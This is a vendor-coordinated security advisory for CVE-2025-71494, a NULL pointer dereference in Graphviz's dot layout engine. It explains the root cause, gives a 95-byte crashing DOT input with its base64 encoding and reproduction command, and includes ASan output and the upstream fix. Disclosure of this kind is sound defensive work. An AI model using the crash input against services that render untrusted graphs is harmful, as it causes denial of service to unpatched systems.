# Graphviz: NULL Pointer Dereference in `build_ranks()` with an Empty Cluster Node List

- **Advisory ID:** MCSAID-2025-030
- **CVE ID:** [CVE-2025-71494](https://www.cve.org/CVERecord?id=CVE-2025-71494)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** Medium (CVSS 5.5 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:N/A:H)
- **CVSS 4.0:** 6.8 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** NULL pointer dereference leading to denial of service
- **Current state:** Fix released by vendor in Graphviz 16.1.2
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-476: NULL Pointer Dereference](https://cwe.mitre.org/data/definitions/476.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 16.1.2 contains a NULL pointer dereference in the crossing minimisation phase of the `dot` layout engine. When `build_ranks()` (`lib/dotgen/mincross.c`) is called for a cluster, it walks to the end of the cluster's node list without checking that the list has at least one element. A graph with nested clusters whose only node is also a member of a `rank=same` subgraph leaves a cluster with an empty node list, and the walk dereferences a NULL pointer.

A 95-byte DOT file is sufficient to crash `dot` and applications that lay out graphs through `libgvc`.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 16.1.2 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 16.1.2 and later | Fixed |

The CVE record lists all Graphviz versions before 16.1.2 as affected.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can crash the process. For the `dot` command line tool this aborts the rendering job; for applications that perform layout in-process through `libgvc`, the whole application terminates. The result is a denial of service. The fault is a read through a NULL pointer, so no memory corruption or information disclosure is expected from this issue.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The reproducer is 95 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

For clusters, `build_ranks()` needs to process the node list back to front and therefore first advances to the last node:

`lib/dotgen/mincross.c` ([Graphviz 16.1.1, lines 1222–1231](https://gitlab.com/graphviz/graphviz/-/blob/16.1.1/lib/dotgen/mincross.c#L1222-L1231)):

```c
  const bool walkbackwards = g != agroot(g); // if this is a cluster, need to
                                             // walk GD_nlist backward to
                                             // preserve input node order
  if (walkbackwards) {
    for (ns = GD_nlist(g); ND_next(ns); ns = ND_next(ns)) {
      ;
    }
  } else {
    ns = GD_nlist(g);
  }
```

The loop condition evaluates `ND_next(ns)` for the head of the list without testing `ns` itself. If `GD_nlist(g)` is NULL the very first evaluation dereferences a NULL pointer.

In the reproducer the node of the inner cluster is also listed in a `rank=same` subgraph. It is removed from the cluster (`0000000000000 was already in a rankset, deleted from cluster ...`), so the cluster reaches `build_ranks()` through `expand_cluster()` with an empty node list.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_22.dot`, reported in [#2762](https://gitlab.com/graphviz/graphviz/-/issues/2762)):

```dot
graph{0[]subgraph cluster{0subgraph cluster{0000000000000}}[0=0]{rank=same 0000000000000[0=0]}}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_22.dot <<'EOF'
Z3JhcGh7MFtdc3ViZ3JhcGggY2x1c3Rlcnswc3ViZ3JhcGggY2x1c3RlcnswMDAwMDAwMDAwMDAw
fX1bMD0wXXtyYW5rPXNhbWUgMDAwMDAwMDAwMDAwMFswPTBdfX0=
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_22.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '0s' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_22.dot splits into two tokens
Warning: 0000000000000 was already in a rankset, deleted from cluster %1
AddressSanitizer:DEADLYSIGNAL
=================================================================
==2019157==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000010 (pc 0x60214b137325 bp 0x7ffdc8f37940 sp 0x7ffdc8f377f0 T0)
==2019157==The signal is caused by a READ memory access.
==2019157==Hint: address points to the zero page.
    #0 0x60214b137325 in build_ranks /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:1326
    #1 0x60214b155f23 in expand_cluster /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:284
    #2 0x60214b139be1 in mincross_clust /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:621
    #3 0x60214b139d15 in mincross_clust /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:633
    #4 0x60214b13b0db in dot_mincross /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:454
    #5 0x60214b1077c2 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:310
    #6 0x60214b108896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #7 0x60214b108896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #8 0x60214b23c408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #9 0x60214b105834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #10 0x73cac2c2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #11 0x73cac2c2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #12 0x60214b105604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /htp/graphviz/graphviz-git/lib/dotgen/mincross.c:1326 in build_ranks
==2019157==ABORTING
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix checks the list head before following it:

```diff
--- a/lib/dotgen/mincross.c
+++ b/lib/dotgen/mincross.c
@@ -1223,7 +1223,7 @@ int build_ranks(graph_t *g, int pass) {
                                              // walk GD_nlist backward to
                                              // preserve input node order
   if (walkbackwards) {
-    for (ns = GD_nlist(g); ND_next(ns); ns = ND_next(ns)) {
+    for (ns = GD_nlist(g); ns != NULL && ND_next(ns); ns = ND_next(ns)) {
       ;
     }
   } else {
```

The 16.1.2 changelog lists it as: "A dot layout crash when dealing with empty node lists has been fixed. #2762".

- Upstream fix: [`d4bffbb007c9`](https://gitlab.com/graphviz/graphviz/-/commit/d4bffbb007c9e1403dcc07ae00b2fadc6794d725) – dotgen build_ranks: anticipate an empty list of points
- Released in [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2) (2026-11-20)

---

## Recommendations

- Upgrade to Graphviz 16.1.2 or later, or backport the upstream fix listed above.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issue #2762)
- 2026-11-08 – Fix committed upstream (`d4bffbb0`); issue #2762 closed
- 2026-11-20 – Graphviz 16.1.2 released with the fix
- 2026-12-17 – CVE-2025-71494 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2762 – AddressSanitizer: SEGV lib/dotgen/mincross.c:1326 in build_ranks](https://gitlab.com/graphviz/graphviz/-/issues/2762)
- Upstream fix: [dotgen build_ranks: anticipate an empty list of points](https://gitlab.com/graphviz/graphviz/-/commit/d4bffbb007c9e1403dcc07ae00b2fadc6794d725)
- Release: [Graphviz 16.1.2](https://gitlab.com/graphviz/graphviz/-/releases/16.1.2)
- CVE record: [CVE-2025-71494](https://www.cve.org/CVERecord?id=CVE-2025-71494)
- VulnCheck advisory: [Graphviz before 16.1.2 NULL Pointer Dereference via build_ranks](https://www.vulncheck.com/advisories/graphviz-before-16.1.2-null-pointer-dereference-via-build-ranks)
- Marlink Cyber Security Advisory: [MCSAID-2025-030](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-030-graphviz-null-pointer-dereference-build-ranks.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
